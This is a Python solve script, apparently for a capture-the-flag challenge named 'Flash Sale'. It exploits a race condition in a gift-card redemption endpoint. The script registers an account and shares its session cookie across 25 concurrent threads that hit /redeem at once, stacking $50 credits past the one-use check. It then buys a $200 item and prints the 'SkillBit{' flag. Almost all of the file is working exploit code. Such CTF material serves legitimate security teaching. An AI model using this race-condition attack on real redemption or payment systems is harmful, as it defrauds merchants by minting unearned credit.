#!/usr/bin/env python3
"""
Flash Sale solve script.

The gift-card redemption checks "have you used this code?" and then, after a
short processor round-trip, credits your balance and records the redemption.
Those two steps aren't atomic, so if we fire many redemptions at once they all
pass the check before any of them records anything, and each one credits $50.
Stack enough credit to buy the $200 Founders Edition Hoodie, which prints the
flag.

Usage: python3 solve.py http://HOST:PORT
"""
import secrets
import sys
import threading
import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:8088"
USER = "racer_" + secrets.token_hex(4)
PW = "racer-pw"
HOODIE_ID = 4
BURST = 25

s = requests.Session()
s.post(f"{BASE}/register", data={"username": USER, "password": PW})
s.post(f"{BASE}/login", data={"username": USER, "password": PW})

# Reuse the authenticated cookie across all threads and let them collide in the
# check-then-credit window.
cookies = s.cookies.copy()


def redeem():
    requests.post(f"{BASE}/redeem", data={"code": "FLASH50"},
                  cookies=cookies)


threads = [threading.Thread(target=redeem) for _ in range(BURST)]
for t in threads:
    t.start()
for t in threads:
    t.join()

# Buy the flag item now that the balance is stacked.
r = s.post(f"{BASE}/buy", data={"item": HOODIE_ID}, allow_redirects=True)
for line in r.text.splitlines():
    if "SkillBit{" in line:
        start = line.index("SkillBit{")
        end = line.index("}", start) + 1
        print(line[start:end])
        break
else:
    print("[!] no flag yet; raise BURST and retry")
    sys.exit(1)